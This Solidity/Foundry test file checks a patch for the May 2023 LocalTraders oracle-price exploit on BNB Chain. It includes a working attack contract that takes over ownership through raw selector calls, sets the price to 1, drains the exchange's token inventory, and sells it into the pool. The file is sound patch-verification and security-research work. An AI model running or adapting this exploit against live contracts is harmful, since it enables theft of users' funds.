// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the LocalTraders (May 2023) oracle-price drain.
//
// The fix (patch/fix.diff): LCTExchange.buyTokens() reads the oracle once and
// reverts unless that price is at least the LCT/WBNB pool spot (wei of BNB per
// LCT). The patched runtime in patch/runtime/<address>.hex is that source
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-05-LocalTrader_exp --match-path test/LocalTrader_patch.sol -vv

interface ILCTExchange {
    function buyTokens() external payable returns (uint256 rate, uint256 value);
    function getLivePriceFromInheritance() external view returns (uint256);
}

interface IReserves {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32);
}

ILCTExchange constant EXCHANGE = ILCTExchange(0xcE3e12bD77DD54E20a18cB1B94667F3E697bea06);
IERC20 constant LCT = IERC20(0x5C65BAdf7F97345B7B92776b22255c973234EfE7);
WBNB constant WBNB_TOKEN = WBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
address constant PAIR = 0x64b266Cd63fF3239E6491d6c2c58A5B8552c8724;

/// The DeFiHackLabs attack from test/LocalTrader_exp.sol, moved into its own
/// contract so it can run against both versions.
contract LCTAttacker {
    address constant PROXY = 0x303554d4D8Bd01f18C6fA4A8df3FF57A96071a41;
    IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));

    function run() external {
        bytes4 selector1 = 0xb5863c10;
        address temp = 0x0567F2323251f0Aab15c8dFb1967E4e8A7D42aeE;
        bytes memory data1 = new bytes(36);
        assembly {
            mstore(add(data1, 0x20), selector1)
            mstore(add(data1, 0x24), temp)
        }
        (bool success1,) = PROXY.call(data1);
        require(success1, "change ownership failed");

        bytes4 selector2 = 0x925d400c;
        uint256 newPrice = 1;
        bytes memory data2 = new bytes(36);
        assembly {
            mstore(add(data2, 0x20), selector2)
            mstore(add(data2, 0x24), newPrice)
        }
        (bool success2,) = PROXY.call(data2);
        require(success2, "manipulate price failed");

        uint256 amount = LCT.balanceOf(address(EXCHANGE)) / 1e18;
        EXCHANGE.buyTokens{value: amount}();

        LCT.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(LCT);
        path[1] = address(WBNB_TOKEN);
        ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(
            LCT.balanceOf(address(this)), 0, path, address(this), block.timestamp + 1000
        );
    }

    receive() external payable {}
}

contract LocalTraderPatchTest is Test {
    uint256 constant SEED = 1 ether;
    uint256 constant LIVE_PRICE = 22_380_000_000_000;
    string constant PATCHED_RUNTIME = "patch/runtime/0xce3e12bd77dd54e20a18cb1b94667f3e697bea06.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_460_897);
        vm.label(address(EXCHANGE), "LCTExchange");
        vm.label(address(LCT), "LCT");
        vm.label(PAIR, "LCT/WBNB pair");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(EXCHANGE), code);
    }

    function _attack() internal returns (LCTAttacker attacker) {
        attacker = new LCTAttacker();
        vm.deal(address(attacker), SEED);
        attacker.run();
    }

    /// Control: the unpatched exchange sells its inventory for dust, and the dump takes the pool's WBNB.
    function test_vulnerable_cheapOracleDrainsInventory() public {
        uint256 exBefore = LCT.balanceOf(address(EXCHANGE));
        uint256 pairBefore = WBNB_TOKEN.balanceOf(PAIR);
        LCTAttacker attacker = _attack();
        emit log_named_decimal_uint("vulnerable: attacker BNB", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: exchange LCT left", LCT.balanceOf(address(EXCHANGE)), 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB left", WBNB_TOKEN.balanceOf(PAIR), 18);
        assertGt(address(attacker).balance, SEED + 380 ether, "vulnerable attacker should profit ~383 BNB");
        assertLt(LCT.balanceOf(address(EXCHANGE)), 1 ether, "vulnerable exchange inventory should be gone");
        assertLt(WBNB_TOKEN.balanceOf(PAIR), pairBefore, "vulnerable pair should lose WBNB");
        assertGt(exBefore - LCT.balanceOf(address(EXCHANGE)), 32_000_000 ether, "vulnerable sale should move the inventory");
    }

    /// The patched exchange reverts the same buy, so neither the inventory nor the pool moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 exLct = LCT.balanceOf(address(EXCHANGE));
        uint256 exBnb = address(EXCHANGE).balance;
        uint256 pairWbnb = WBNB_TOKEN.balanceOf(PAIR);
        LCTAttacker attacker = new LCTAttacker();
        vm.deal(address(attacker), SEED);
        vm.expectRevert(abi.encodeWithSignature("Error(string)", "price below pool"));
        attacker.run();
        emit log_named_decimal_uint("patched: exchange LCT", LCT.balanceOf(address(EXCHANGE)), 18);
        emit log_named_decimal_uint("patched: attacker BNB", address(attacker).balance, 18);
        assertEq(LCT.balanceOf(address(EXCHANGE)), exLct, "exchange keeps its LCT");
        assertEq(address(EXCHANGE).balance, exBnb, "exchange takes no BNB");
        assertEq(WBNB_TOKEN.balanceOf(PAIR), pairWbnb, "pool keeps its WBNB");
        assertEq(LCT.balanceOf(address(attacker)), 0, "attacker receives no LCT");
        assertEq(address(attacker).balance, SEED, "attacker keeps only the seed");
    }

    /// An honest buy at the listed oracle price still pays that rate and leaves the BNB in the exchange.
    function test_patched_honestBuyAtListedPrice() public {
        _applyPatch();
        uint256 price = EXCHANGE.getLivePriceFromInheritance();
        assertEq(price, LIVE_PRICE, "fork oracle price");
        (uint112 reserveLct, uint112 reserveBnb,) = IReserves(PAIR).getReserves();
        emit log_named_uint("honest: reserve LCT", reserveLct);
        emit log_named_uint("honest: reserve WBNB", reserveBnb);
        assertGe(price * uint256(reserveLct), uint256(reserveBnb) * 1e18, "listed price is not cheaper than the pool");
        uint256 pay = 1 ether;
        uint256 expectLct = (pay / price) * 1 ether;
        address buyer = makeAddr("buyer");
        vm.deal(buyer, pay);
        uint256 exLct = LCT.balanceOf(address(EXCHANGE));
        uint256 exBnb = address(EXCHANGE).balance;

        vm.prank(buyer);
        (uint256 rate, uint256 paid) = EXCHANGE.buyTokens{value: pay}();

        emit log_named_decimal_uint("honest: LCT out", LCT.balanceOf(buyer), 18);
        emit log_named_decimal_uint("honest: price", rate, 0);
        assertEq(rate, price, "returned rate is the checked price");
        assertEq(paid, pay, "returned value is msg.value");
        assertEq(LCT.balanceOf(buyer), expectLct, "buyer receives the listed amount");
        assertEq(LCT.balanceOf(address(EXCHANGE)), exLct - expectLct, "inventory decreases by the sale");
        assertEq(address(EXCHANGE).balance, exBnb + pay, "exchange keeps the BNB");
    }
}
